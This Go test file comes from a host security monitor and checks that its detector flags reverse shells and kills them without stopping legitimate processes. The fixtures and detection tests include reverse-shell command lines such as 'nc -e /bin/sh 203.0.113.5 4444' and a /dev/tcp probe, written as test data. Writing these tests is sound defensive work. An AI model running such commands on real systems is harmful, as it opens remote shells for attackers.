package checks

import (
	"cmp"
	"context"
	"os"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/pidginhost/csm/internal/alert"
	"github.com/pidginhost/csm/internal/config"
)

// netProcTable adds the connection tables every process of the host sees.
type netProcTable struct {
	*webProcTable
	tcp, udp string
	pipes    map[string]os.FileInfo
}

func (m *netProcTable) ReadFile(name string) ([]byte, error) {
	if strings.HasSuffix(name, "/net/tcp") {
		return []byte(m.tcp), nil
	}
	if strings.HasSuffix(name, "/net/tcp6") {
		return []byte(remoteShellTCP6), nil
	}
	if strings.HasSuffix(name, "/net/udp") {
		return []byte(m.udp), nil
	}
	return m.webProcTable.ReadFile(name)
}

func (m *netProcTable) Stat(name string) (os.FileInfo, error) {
	target, err := m.Readlink(name)
	if err != nil {
		return nil, err
	}
	if info, ok := m.pipes[target]; ok {
		return info, nil
	}
	return nil, os.ErrNotExist
}

func (m *netProcTable) Readlink(name string) (string, error) {
	if strings.HasSuffix(name, "/ns/net") && name != "/proc/self/ns/net" {
		return "net:[1]", nil
	}
	return m.webProcTable.Readlink(name)
}

const (
	pythonPath = "/usr/bin/python3.9"
	nodePath   = "/home/alice/.nvm/versions/node/v22/bin/node"

	// Inodes 9001 and 9002 connect out to 203.0.113.5:4444, 9003 to loopback.
	// 9004 was accepted by root's listener on 2083, 9005 by alice's on 5555.
	remoteShellTCP = `  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0A0200C0:C001 057100CB:115C 01 00000000:00000000 00:00000000 00000000  1001        0 9001 1 0
   1: 0A0200C0:C002 057100CB:115C 01 00000000:00000000 00:00000000 00000000  1001        0 9002 1 0
   2: 0100007F:C003 0100007F:115C 01 00000000:00000000 00:00000000 00000000  1001        0 9003 1 0
   3: 00000000:0823 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 9100 1 0
   4: 0A0200C0:0823 057100CB:D431 01 00000000:00000000 00:00000000 00000000  1001        0 9004 1 0
   5: 00000000:15B3 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1001        0 9101 1 0
   6: 0A0200C0:15B3 057100CB:D432 01 00000000:00000000 00:00000000 00000000  1001        0 9005 1 0
   7: 0A0200C0:0824 057100CB:D434 01 00000000:00000000 00:00000000 00000000  1001        0 9009 1 0
`
)

// An IPv6 socket may use the port of a root service that listens on IPv4 only,
// and the reverse. Port 0x0824 is a root service on IPv6 that also takes IPv4.
const remoteShellTCP6 = `  sl  local_address                         remote_address                        st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: B80D012000000000000000000A000000:0823 B80D0120000000000000000014000000:115C 01 00000000:00000000 00:00000000 00000000  1001        0 9007 1 0
   1: 00000000000000000000000000000000:0824 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 9102 1 0
   2: 0000000000000000FFFF00000A0200C0:0824 0000000000000000FFFF0000057100CB:D433 01 00000000:00000000 00:00000000 00000000  1001        0 9008 1 0
   3: 0000000000000000FFFF000000000000:0825 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 9103 1 0
   4: B80D012000000000000000000A000000:0825 B80D0120000000000000000014000000:115C 01 00000000:00000000 00:00000000 00000000  1001        0 9010 1 0
`

// A UDP socket may use the number of a TCP port root listens on.
const remoteShellUDP = `   sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0A0200C0:0823 057100CB:115C 01 00000000:00000000 00:00000000 00000000  1001        0 9006 1 0
`

type remoteShellCase struct {
	name    string
	exe     string
	argv    []string
	fds     []string
	tty     int
	uid     string
	parent  *fakeProc
	pfds    []string
	sibling *fakeProc
	sfds    []string
	bridge  []string
	peer    string
}

const remoteShellPID = 700

func (tc remoteShellCase) install(t *testing.T) {
	t.Helper()
	uid := tc.uid
	if uid == "" {
		uid = "1001"
	}
	procs := map[int]fakeProc{remoteShellPID: {ppid: 1, uid: uid, exe: tc.exe, tty: tc.tty}}
	fds := map[int][]string{remoteShellPID: tc.fds, 600: tc.pfds, 800: tc.sfds}
	if tc.parent != nil {
		procs[600] = *tc.parent
		shell := procs[remoteShellPID]
		shell.ppid = 600
		procs[remoteShellPID] = shell
	}
	if tc.sibling != nil {
		procs[800] = *tc.sibling
	}
	if tc.bridge != nil {
		procs[900] = fakeProc{ppid: 1, uid: uid, exe: "/usr/bin/cat"}
		fds[900] = tc.bridge
	}
	var cmdline string
	if len(tc.argv) > 0 {
		cmdline = strings.Join(tc.argv, "\x00") + "\x00"
	}
	table := &netProcTable{tcp: remoteShellTCP, udp: remoteShellUDP, webProcTable: &webProcTable{
		procTable: &procTable{procs: procs, uptime: 100000}, fds: fds,
		cmdlines: map[int]string{remoteShellPID: cmdline},
	}}
	table.pipes = make(map[string]os.FileInfo)
	for _, descriptors := range fds {
		for _, path := range descriptors {
			if table.pipes[path] != nil || (!strings.HasPrefix(path, "pipe:[") && path != "/tmp/f") {
				continue
			}
			reader, writer, err := os.Pipe()
			if err != nil {
				t.Fatal(err)
			}
			info, err := reader.Stat()
			reader.Close()
			writer.Close()
			if err != nil {
				t.Fatal(err)
			}
			table.pipes[path] = info
		}
	}
	withMockOS(t, table)
}

func suspiciousProcessFindings(t *testing.T) []alert.Finding {
	t.Helper()
	var out []alert.Finding
	for _, f := range CheckSuspiciousProcesses(context.Background(), &config.Config{}, nil) {
		if f.Check == "suspicious_process" && f.PID == remoteShellPID {
			out = append(out, f)
		}
	}
	return out
}

func autoKilled(t *testing.T, findings []alert.Finding) []int {
	t.Helper()
	calls := withSimulatedProcessSignal(t)
	cfg := &config.Config{}
	cfg.AutoResponse.Enabled, cfg.AutoResponse.KillProcesses = true, true
	cfg.AutoResponse.DryRun = new(false)
	AutoKillProcesses(context.Background(), cfg, findings)
	return calls.signaled
}

// The shapes were recorded from real shells on AlmaLinux 9 and Debian 12.
func TestRemoteShellIsCriticalAndStopped(t *testing.T) {
	remote, other := socketFD(9001), socketFD(9002)
	for _, tc := range []remoteShellCase{
		{name: "bash dev tcp", exe: bashPath, argv: []string{"bash", "-i"}, fds: []string{remote, remote, remote}},
		{name: "python child shell", exe: "/usr/bin/dash", argv: []string{"/bin/sh", "-i"}, fds: []string{remote, remote, remote},
			parent: &fakeProc{ppid: 1, uid: "1001", exe: pythonPath}, pfds: []string{remote, remote, remote}},
		{name: "python terminal", exe: bashPath, argv: []string{"/bin/bash"}, fds: []string{"/dev/pts/3", "/dev/pts/3"}, tty: 34819,
			parent: &fakeProc{ppid: 1, uid: "1001", exe: pythonPath}, pfds: []string{remote, remote, remote}},
		{name: "EL8 system python terminal", exe: bashPath, argv: []string{"/bin/bash"}, fds: []string{"/dev/pts/3", "/dev/pts/3"}, tty: 34819,
			parent: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/libexec/platform-python3.6"}, pfds: []string{remote, remote, remote}},
		{name: "EL8 system python after update", exe: bashPath, argv: []string{"bash"}, fds: []string{"/dev/pts/3", "/dev/pts/3"}, tty: 34819,
			parent: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/libexec/platform-python3.6 (deleted)"}, pfds: []string{remote, remote}},
		{name: "netcat exec", exe: bashPath, argv: []string{"/bin/bash"}, fds: []string{"pipe:[1]", "pipe:[2]"},
			parent: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/ncat"}, pfds: []string{"/dev/null", "/dev/null", "/dev/null", other}},
		{name: "netcat traditional", exe: bashPath, argv: []string{"bash"}, fds: []string{remote, remote}},
		{name: "socat terminal", exe: bashPath, argv: []string{"bash", "-li"}, fds: []string{"/dev/pts/3", "/dev/pts/3"}, tty: 34819,
			parent: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/socat"}, pfds: []string{"/dev/null", "/dev/null", "/dev/null", "/dev/ptmx", other}},
		{name: "fifo and netcat", exe: bashPath, argv: []string{"/bin/sh", "-i"}, fds: []string{"pipe:[11]", "pipe:[12]", "pipe:[12]"},
			bridge:  []string{"/tmp/f", "pipe:[11]"},
			sibling: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/ncat"}, sfds: []string{"pipe:[12]", "/tmp/f", "/dev/null", other}},
		{name: "forwarder opens fifo itself", exe: bashPath, argv: []string{"bash", "-i"}, fds: []string{"pipe:[11]", "pipe:[12]"},
			bridge:  []string{"/dev/null", "pipe:[11]", "/dev/null", "/tmp/f"},
			sibling: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/ncat"}, sfds: []string{"pipe:[12]", "/tmp/f", "/dev/null", other}},
		{name: "named pipe to netcat", exe: bashPath, argv: []string{"sh", "-i"}, fds: []string{"pipe:[12]", "/tmp/f", "/tmp/f"},
			sibling: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/ncat"}, sfds: []string{"/tmp/f", "pipe:[12]", "/dev/null", other}},
		{name: "socat 1.8 terminal", exe: bashPath, argv: []string{"bash", "-li"}, fds: []string{"/dev/pts/3", "/dev/pts/3"}, tty: 34819,
			parent: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/socat1"}, pfds: []string{"/dev/null", "/dev/null", "/dev/null", "/dev/ptmx", other}},
		{name: "options before the interactive flag", exe: bashPath, argv: []string{"bash", "--rcfile", "/dev/null", "-i"}, fds: []string{"pipe:[11]", "pipe:[12]"},
			sibling: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/ncat"}, sfds: []string{"pipe:[12]", "pipe:[11]", "/dev/null", other}},
		{name: "udp beside a root listener", exe: bashPath, argv: []string{"sh", "-i"}, fds: []string{socketFD(9006), socketFD(9006)}},
		{name: "blank program name", exe: bashPath, argv: []string{"", "-i"}, fds: []string{remote, remote}},
		{name: "blank program name alone", exe: bashPath, argv: []string{""}, fds: []string{remote, remote}},
		{name: "terminal with input and output on the connection", exe: bashPath, argv: []string{""}, tty: 34817, fds: []string{remote, remote, "/dev/pts/1"}},
		{name: "terminal with input and errors on the connection", exe: bashPath, argv: []string{""}, tty: 34817, fds: []string{remote, "/dev/pts/1", remote}},
		{name: "busybox", exe: "/usr/bin/busybox", argv: []string{"busybox", "sh", "-i"}, fds: []string{remote, remote}},
		{name: "ipv6 beside a root ipv4 listener", exe: bashPath, argv: []string{"bash", "-i"}, fds: []string{socketFD(9007), socketFD(9007)}, peer: "[2001:db8::14]:"},
		{name: "ipv6 beside a mapped wildcard", exe: bashPath, argv: []string{"bash", "-i"}, fds: []string{socketFD(9010), socketFD(9010)}, peer: "[2001:db8::14]:4444"},
		{name: "own listener", exe: bashPath, argv: []string{"bash"}, fds: []string{socketFD(9005), socketFD(9005)}},
		{name: "web server account", exe: bashPath, argv: []string{"bash", "-i"}, fds: []string{remote, remote}, uid: "48"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			tc.install(t)
			findings := suspiciousProcessFindings(t)
			if len(findings) != 1 || findings[0].Severity != alert.Critical || !strings.Contains(findings[0].Details, cmp.Or(tc.peer, "203.0.113.5:")) {
				t.Fatalf("findings = %+v, want one Critical naming the remote address", findings)
			}
			if got := autoKilled(t, findings); !slices.Equal(got, []int{remoteShellPID}) {
				t.Fatalf("signaled = %v, want the shell", got)
			}
		})
	}
}

// Command lines name projects, files and hosts. None of these is a process
// CSM may stop, whatever words it carries and wherever it is installed.
func TestCommandLineAloneNeverStopsAProcess(t *testing.T) {
	remote := socketFD(9001)
	for _, tc := range []struct {
		remoteShellCase
		reported bool
	}{
		{remoteShellCase{name: "node reverse proxy", exe: nodePath, argv: []string{"node", "/home/alice/app/reverse-proxy.js"}, fds: []string{"/dev/null", remote}}, false},
		{remoteShellCase{name: "local reverse proxy", exe: "/usr/local/bin/caddy", argv: []string{"caddy", "reverse-proxy", "--to", ":9000"}}, false},
		{remoteShellCase{name: "rsync over ssh", exe: "/home/alice/bin/rsync", argv: []string{"rsync", "-e", "ssh", "a", "b:"}}, false},
		{remoteShellCase{name: "named project", exe: nodePath, argv: []string{"node", "/home/alice/gsocket-notes/app.js"}}, true},
		{remoteShellCase{name: "port probe", exe: "/home/alice/bin/bash", argv: []string{"bash", "-c", "echo > /dev/tcp/203.0.113.5/443"}}, true},
		{remoteShellCase{name: "netcat exec", exe: "/home/alice/bin/nc", argv: []string{"nc", "-v", "-e", "/bin/sh", "203.0.113.5", "4444"}}, true},
		{remoteShellCase{name: "terminal session", exe: "/home/alice/bin/bash", argv: []string{"bash", "-i"}, fds: []string{"/dev/pts/1", "/dev/pts/1"}, tty: 34817,
			parent: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/sbin/sshd"}, pfds: []string{"/dev/null", "/dev/null", "/dev/null", remote}}, true},
		{remoteShellCase{name: "session daemon on the connection", exe: "/home/alice/bin/bash", argv: []string{"bash", "-i"}, fds: []string{"/dev/pts/1", "/dev/pts/1"}, tty: 34817,
			parent: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/sbin/sshd"}, pfds: []string{remote, remote}}, true},
		{remoteShellCase{name: "system helper with interpreter prefix", exe: bashPath, argv: []string{"bash"}, fds: []string{"/dev/pts/1", "/dev/pts/1"}, tty: 34817,
			parent: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/libexec/platform-python3.6-helper"}, pfds: []string{remote, remote}}, false},
		{remoteShellCase{name: "panel session with interpreter basename", exe: bashPath, argv: []string{"bash"}, fds: []string{"/dev/pts/1", "/dev/pts/1"}, tty: 34817,
			parent: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/local/cpanel/bin/platform-python3.6"}, pfds: []string{remote, remote}}, false},
		{remoteShellCase{name: "EL8 python starts shell on its own terminal", exe: bashPath, argv: []string{"bash"}, fds: []string{"/dev/pts/1", "/dev/pts/1"}, tty: 34817,
			parent: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/libexec/platform-python3.6", tty: 34817}, pfds: []string{remote, remote}}, false},
		{remoteShellCase{name: "service runs a script file", exe: "/home/alice/bin/bash", argv: []string{"bash"}, fds: []string{"/home/alice/deploy.sh", "/home/alice/deploy.log"},
			parent: &fakeProc{ppid: 1, uid: "1001", exe: pythonPath}, pfds: []string{remote, remote}}, false},
		{remoteShellCase{name: "service feeds a generated script", exe: "/home/alice/bin/bash", argv: []string{"bash"}, fds: []string{"pipe:[11]", "/home/alice/deploy.log"},
			parent: &fakeProc{ppid: 1, uid: "1001", exe: pythonPath}, pfds: []string{remote, remote}}, false},
		{remoteShellCase{name: "relay runs a script file", exe: "/home/alice/bin/bash", argv: []string{"bash"}, fds: []string{"/home/alice/deploy.sh", "pipe:[12]"},
			parent: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/ncat"}, pfds: []string{"/dev/null", "/dev/null", "/dev/null", remote}}, false},
		{remoteShellCase{name: "script option to a remote database", exe: "/home/alice/bin/bash", argv: []string{"bash", "-s", "--", "-i", "customers.csv"}, fds: []string{"pipe:[11]", "pipe:[12]"},
			sibling: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/mysql"}, sfds: []string{"pipe:[12]", "/dev/null", "/dev/null", remote}}, false},
		{remoteShellCase{name: "two connections of one daemon", exe: "/home/alice/bin/bash", argv: []string{"bash"}, fds: []string{"/dev/pts/1", "/dev/pts/1"}, tty: 34817,
			parent: &fakeProc{ppid: 1, uid: "1001", exe: pythonPath}, pfds: []string{remote, socketFD(9002)}}, false},
		{remoteShellCase{name: "shared terminal", exe: "/home/alice/bin/bash", argv: []string{"bash", "-i"}, fds: []string{"/dev/pts/1", "/dev/pts/1"}, tty: 34817,
			sibling: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/ssh"}, sfds: []string{"/dev/pts/1", "/dev/pts/1", "/dev/pts/1", remote}}, true},
		{remoteShellCase{name: "loopback peer", exe: "/home/alice/bin/bash", argv: []string{"bash", "-i"}, fds: []string{socketFD(9003), socketFD(9003)}}, true},
		{remoteShellCase{name: "ipv4 client of a root ipv6 service", exe: "/home/alice/bin/bash", argv: []string{"bash", "-i"}, fds: []string{socketFD(9008), socketFD(9008)}}, true},
		{remoteShellCase{name: "root service converted its client to ipv4", exe: "/home/alice/bin/bash", argv: []string{"bash", "-i"}, fds: []string{socketFD(9009), socketFD(9009)}}, true},
		{remoteShellCase{name: "service run by root", exe: "/home/alice/bin/bash", argv: []string{"bash", "-i"}, fds: []string{socketFD(9004), socketFD(9004)}}, true},
		{remoteShellCase{name: "script reading a connection", exe: "/home/alice/bin/bash", argv: []string{"bash", "handler.sh"}, fds: []string{remote, remote}}, false},
		{remoteShellCase{name: "empty command line", exe: bashPath, fds: []string{remote, remote}}, false},
		{remoteShellCase{name: "blank name with script", exe: bashPath, argv: []string{"", "handler.sh"}, fds: []string{remote, remote}}, false},
		{remoteShellCase{name: "blank name with command", exe: bashPath, argv: []string{"", "-c", "read line"}, fds: []string{remote, remote}}, false},
		{remoteShellCase{name: "terminal reads a network response", exe: bashPath, argv: []string{""}, tty: 34817, fds: []string{remote, "/dev/pts/1", "/dev/pts/1"}}, false},
		{remoteShellCase{name: "interactive terminal reads a network response", exe: bashPath, argv: []string{"bash", "-i"}, tty: 34817, fds: []string{remote, "/dev/pts/1", "/dev/pts/1"}}, true},
		{remoteShellCase{name: "generated script to a log host", exe: "/home/alice/bin/bash", argv: []string{"bash"}, fds: []string{"pipe:[11]", "pipe:[12]"},
			sibling: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/ssh"}, sfds: []string{"pipe:[12]", "/dev/null", "/dev/null", remote}}, false},
		{remoteShellCase{name: "local terminal sends output to netcat", exe: bashPath, argv: []string{"bash", "-i"}, fds: []string{"/dev/pts/1", "pipe:[12]"}, tty: 34817,
			sibling: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/ncat"}, sfds: []string{"pipe:[12]", "/dev/null", "/dev/null", remote}}, true},
		{remoteShellCase{name: "interactive script to remote database", exe: bashPath, argv: []string{"bash", "-i"}, fds: []string{"pipe:[11]", "pipe:[12]"},
			sibling: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/mysql"}, sfds: []string{"pipe:[12]", "pipe:[13]", "/dev/null", remote}}, true},
		{remoteShellCase{name: "one way to netcat", exe: bashPath, argv: []string{"bash", "-i"}, fds: []string{"pipe:[11]", "pipe:[12]"},
			sibling: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/ncat"}, sfds: []string{"pipe:[12]", "/dev/null", "/dev/null", remote}}, true},
		{remoteShellCase{name: "missing forwarder", exe: bashPath, argv: []string{"bash", "-i"}, fds: []string{"pipe:[11]", "pipe:[12]"},
			sibling: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/bin/ncat"}, sfds: []string{"pipe:[12]", "/tmp/f", "/dev/null", remote}}, true},
		{remoteShellCase{name: "other account reads the pipe", exe: "/home/alice/bin/bash", argv: []string{"bash", "-i"}, fds: []string{"pipe:[11]", "pipe:[12]"},
			sibling: &fakeProc{ppid: 1, uid: "1002", exe: "/usr/bin/ncat"}, sfds: []string{"pipe:[12]", "/dev/null", "/dev/null", remote}}, true},
		{remoteShellCase{name: "application starts a shell", exe: "/home/alice/bin/bash", argv: []string{"bash", "-i"}, fds: []string{"/dev/pts/1", "/dev/pts/1"}, tty: 34817,
			parent: &fakeProc{ppid: 1, uid: "1001", exe: nodePath}, pfds: []string{"/dev/null", "pipe:[4]", "/dev/null", remote}}, true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			tc.install(t)
			findings := suspiciousProcessFindings(t)
			if reported := len(findings) == 1 && findings[0].Severity == alert.High; reported != tc.reported || !reported && len(findings) != 0 {
				t.Fatalf("findings = %+v, want reported=%v as High", findings, tc.reported)
			}
			if got := autoKilled(t, findings); len(got) != 0 {
				t.Fatalf("signaled %v", got)
			}
		})
	}
}

// Evidence is read again through the captured process: a shell whose
// connection is gone by then is refused.
func TestRemoteShellIsRecheckedBeforeTheSignal(t *testing.T) {
	remote := socketFD(9001)
	for _, exe := range []string{bashPath, "/bin/bash", "/home/alice/bin/bash"} {
		t.Run(exe, func(t *testing.T) {
			tc := remoteShellCase{exe: exe, argv: []string{"bash", "-i"}, fds: []string{remote, remote}}
			tc.install(t)
			findings := suspiciousProcessFindings(t)
			if len(findings) != 1 {
				t.Fatalf("findings = %+v", findings)
			}
			tc.fds = []string{"/dev/pts/1", "/dev/pts/1"}
			tc.install(t)
			if got := autoKilled(t, findings); len(got) != 0 {
				t.Fatalf("signaled %v after the shell left the connection", got)
			}
		})
	}
}

func TestRemoteShellRechecksTerminalOutput(t *testing.T) {
	remote := socketFD(9001)
	tc := remoteShellCase{exe: bashPath, argv: []string{""}, tty: 34817, fds: []string{remote, remote}}
	tc.install(t)
	findings := suspiciousProcessFindings(t)
	if len(findings) != 1 || findings[0].Severity != alert.Critical {
		t.Fatalf("findings = %+v", findings)
	}
	tc.fds = []string{remote, "/dev/pts/1", "/dev/pts/1"}
	tc.install(t)
	if got := autoKilled(t, findings); len(got) != 0 {
		t.Fatalf("signaled %v after output returned to the terminal", got)
	}
}

func TestRemoteShellRechecksConvertedClient(t *testing.T) {
	tc := remoteShellCase{exe: bashPath, argv: []string{"bash"}, fds: []string{socketFD(9001), socketFD(9001)}}
	tc.install(t)
	findings := suspiciousProcessFindings(t)
	if len(findings) != 1 || findings[0].Severity != alert.Critical {
		t.Fatalf("findings = %+v", findings)
	}
	tc.fds = []string{socketFD(9009), socketFD(9009)}
	tc.install(t)
	if got := autoKilled(t, findings); len(got) != 0 {
		t.Fatalf("signaled %v after the shell switched to a root service", got)
	}
}

func TestRemoteShellParentChangesDuringSocketRead(t *testing.T) {
	remote := socketFD(9001)
	for _, change := range []string{"parent", "executable", "owner", "input", "output"} {
		t.Run(change, func(t *testing.T) {
			remoteShellCase{exe: bashPath, argv: []string{"bash"}, fds: []string{"/dev/pts/3", "/dev/pts/3"}, tty: 34819,
				parent: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/libexec/platform-python3.6"}, pfds: []string{remote, remote}}.install(t)
			findings := suspiciousProcessFindings(t)
			if len(findings) != 1 || findings[0].Severity != alert.Critical {
				t.Fatalf("findings = %+v", findings)
			}
			table := osFS.(*netProcTable)
			changed := false
			withMockOS(t, &mockOS{readlink: table.Readlink, readFile: func(path string) ([]byte, error) {
				if path == "/proc/600/net/tcp" {
					changed = true
					parent := table.procs[600]
					switch change {
					case "parent":
						shell := table.procs[remoteShellPID]
						shell.ppid = 1
						table.procs[remoteShellPID] = shell
					case "executable":
						parent.exe = "/usr/sbin/sshd"
					case "owner":
						parent.uid = "0"
					case "input":
						table.fds[600][0] = "/dev/null"
					case "output":
						table.fds[600][1] = socketFD(9002)
					}
					table.procs[600] = parent
				}
				return table.ReadFile(path)
			}})
			if got := autoKilled(t, findings); !changed || len(got) != 0 {
				t.Errorf("changed=%v, signaled %v", changed, got)
			}
		})
	}
}

func TestRemoteShellParentDescriptorUnreadable(t *testing.T) {
	remote := socketFD(9001)
	remoteShellCase{exe: bashPath, argv: []string{"bash"}, fds: []string{"/dev/pts/3", "/dev/pts/3"}, tty: 34819,
		parent: &fakeProc{ppid: 1, uid: "1001", exe: "/usr/libexec/platform-python3.6"}, pfds: []string{remote, remote}}.install(t)
	table := osFS
	withMockOS(t, &mockOS{readDir: table.ReadDir, readFile: table.ReadFile, readlink: func(name string) (string, error) {
		if name == "/proc/600/fd/1" {
			return "", os.ErrPermission
		}
		return table.Readlink(name)
	}})
	ctx, collector := withIncompleteCheckCollector(context.Background())
	if got := CheckSuspiciousProcesses(ctx, &config.Config{}, nil); len(got) != 0 || !collector.hasFailed("suspicious_processes") {
		t.Errorf("want incomplete scan with no findings, got %+v", got)
	}
}

func TestRemoteShellChangesDuringSocketRead(t *testing.T) {
	for _, change := range []string{"input", "executable", "owner"} {
		t.Run(change, func(t *testing.T) {
			remoteShellCase{exe: bashPath, argv: []string{"bash"}, fds: []string{socketFD(9001)}}.install(t)
			findings := suspiciousProcessFindings(t)
			if len(findings) != 1 || findings[0].Severity != alert.Critical {
				t.Fatalf("findings = %+v", findings)
			}
			table := osFS.(*netProcTable)
			changed := false
			withMockOS(t, &mockOS{readlink: table.Readlink, readFile: func(path string) ([]byte, error) {
				if path == "/proc/700/net/tcp" {
					changed = true
					proc := table.procs[remoteShellPID]
					switch change {
					case "input":
						table.fds[remoteShellPID][0] = "/dev/pts/1"
					case "executable":
						proc.exe = nodePath
					case "owner":
						proc.uid = "0"
					}
					table.procs[remoteShellPID] = proc
				}
				return table.ReadFile(path)
			}})
			if got := autoKilled(t, findings); !changed || len(got) != 0 {
				t.Errorf("changed=%v, signaled %v", changed, got)
			}
		})
	}
}

type shellReadError struct {
	OS
	path string
}

func (s shellReadError) ReadFile(name string) ([]byte, error) {
	if name == s.path {
		return nil, os.ErrPermission
	}
	return s.OS.ReadFile(name)
}

func TestRemoteShellIncompleteEvidence(t *testing.T) {
	for _, path := range []string{"/proc/700/cmdline", "/proc/700/net/tcp6", "/proc/700/stat"} {
		t.Run(path, func(t *testing.T) {
			remoteShellCase{exe: bashPath, argv: []string{"bash"}, fds: []string{socketFD(9001)}}.install(t)
			findings := suspiciousProcessFindings(t)
			if len(findings) != 1 || findings[0].Severity != alert.Critical {
				t.Fatalf("findings = %+v", findings)
			}
			withMockOS(t, shellReadError{osFS, path})
			ctx, collector := withIncompleteCheckCollector(context.Background())
			if got := CheckSuspiciousProcesses(ctx, &config.Config{}, nil); len(got) != 0 || !collector.hasFailed("suspicious_processes") {
				t.Errorf("want incomplete scan with no findings, got %+v", got)
			}
			if got := autoKilled(t, findings); len(got) != 0 {
				t.Errorf("signaled %v despite unreadable %s", got, path)
			}
		})
	}
}

// The word lsphp in the arguments of another program is not PHP running.
func TestPHPProcessCheckNeedsThePHPProgram(t *testing.T) {
	for exe, want := range map[string]int{
		"/opt/alt/php82/usr/bin/lsphp":         1,
		"/usr/local/lsws/lsphp82/bin/lsphp":    1,
		"/home/alice/.nvm/versions/v22/node":   0,
		"/usr/bin/vim":                         0,
		"/opt/alt/php82/usr/bin/lsphp-wrapped": 1,
	} {
		remoteShellCase{exe: exe, argv: []string{"lsphp:/home/alice/public_html/tmp/lsphp-notes.php"}}.install(t)
		if got := CheckPHPProcesses(context.Background(), &config.Config{}, nil); len(got) != want {
			t.Errorf("%s: findings = %+v, want %d", exe, got, want)
		}
	}
}

func TestPHPProcessUnreadableExecutable(t *testing.T) {
	remoteShellCase{exe: nodePath, argv: []string{"node", "/tmp/lsphp-notes.js"}}.install(t)
	table := osFS
	withMockOS(t, &mockOS{readDir: table.ReadDir, readFile: table.ReadFile, readlink: func(name string) (string, error) {
		if name == "/proc/700/exe" {
			return "", os.ErrPermission
		}
		return table.Readlink(name)
	}})
	ctx, collector := withIncompleteCheckCollector(context.Background())
	if got := CheckPHPProcesses(ctx, &config.Config{}, nil); len(got) != 0 || !collector.hasFailed("php_processes") {
		t.Errorf("want incomplete scan with no PHP finding, got %+v", got)
	}
}

func TestKillPHPProcessRechecksWorker(t *testing.T) {
	tc := remoteShellCase{exe: lsphpPath, argv: []string{"lsphp:/home/alice/public_html/tmp/task.php"}}
	tc.install(t)
	findings := CheckPHPProcesses(context.Background(), &config.Config{}, nil)
	if len(findings) != 1 || findings[0].Severity != alert.Critical {
		t.Fatalf("findings = %+v", findings)
	}
	findings[0].Timestamp = time.Now()
	for _, current := range []remoteShellCase{
		tc,
		{exe: nodePath, argv: tc.argv},
		{exe: lsphpPath, argv: []string{"lsphp:/home/alice/public_html/index.php"}},
	} {
		current.install(t)
		got := autoKilled(t, slices.Clone(findings))
		want := current.exe == tc.exe && slices.Equal(current.argv, tc.argv)
		if (want && !slices.Equal(got, []int{remoteShellPID})) || (!want && len(got) != 0) {
			t.Errorf("%s %v signaled %v, want kill=%v", current.exe, current.argv, got, want)
		}
	}
}

func TestSuspiciousCmdlineNamesTheMatch(t *testing.T) {
	for cmdline, want := range map[string]string{
		"nc -e /bin/sh 203.0.113.5 4444":          "nc -e",
		"/usr/bin/ncat -v -e /bin/sh host 1":      "ncat -v -e",
		`sh -c "nc -nve /bin/sh host 1"`:          "nc -nve",
		"rsync -e ssh a b:":                       "",
		"/opt/sync -e x":                          "",
		"nc -l 8080":                              "",
		"ncat --output=report.log -e /bin/sh":     "ncat -e",
		"nc -E":                                   "",
		"python3 /srv/reverse_geocoder/server.py": "",
	} {
		if got := suspiciousCmdline(cmdline); got != want {
			t.Errorf("suspiciousCmdline(%q) = %q, want %q", cmdline, got, want)
		}
	}
}

func TestConnectedPeersIgnoresMalformedRows(t *testing.T) {
	rows := []string{"", "sl local", "0: zz:1 057100CB:115C 01 0 0 0 1001 0 9 1", "1: 0A0200C0:C001 057100CB 01 0 0 0 1001 0 9 1"}
	if got := connectedPeers(rows, nil); len(got) != 0 {
		t.Fatalf("peers = %v", got)
	}
}

func TestRemoteShellIPv4BesideIPv6OnlyListener(t *testing.T) {
	rows := strings.Split(remoteShellTCP+remoteShellTCP6, "\n")
	for _, tc := range []struct {
		inode string
		want  string
	}{
		{"9102", "203.0.113.5:54324"},
		{"9103", ""},
		{"", ""},
	} {
		peers := connectedPeers(rows, func(inode string) bool { return inode == tc.inode })
		if got := peers["9009"]; got != tc.want {
			t.Errorf("IPv6-only inode %q, peer = %q, want %q", tc.inode, got, tc.want)
		}
	}
}

func TestJavaSocatVariantRanksLikeSocat(t *testing.T) {
	for _, name := range []string{"socat", "socat1"} {
		if reason, _ := javaScriptShape(name + " EXEC:date"); reason != "socat runs a program" {
			t.Errorf("%s alone gave %q", name, reason)
		}
		reason, _ := javaScriptShape(name + " EXEC:date; nc -e date")
		if reason != "netcat runs a program" {
			t.Errorf("%s changed the preferred reason to %q", name, reason)
		}
	}
}
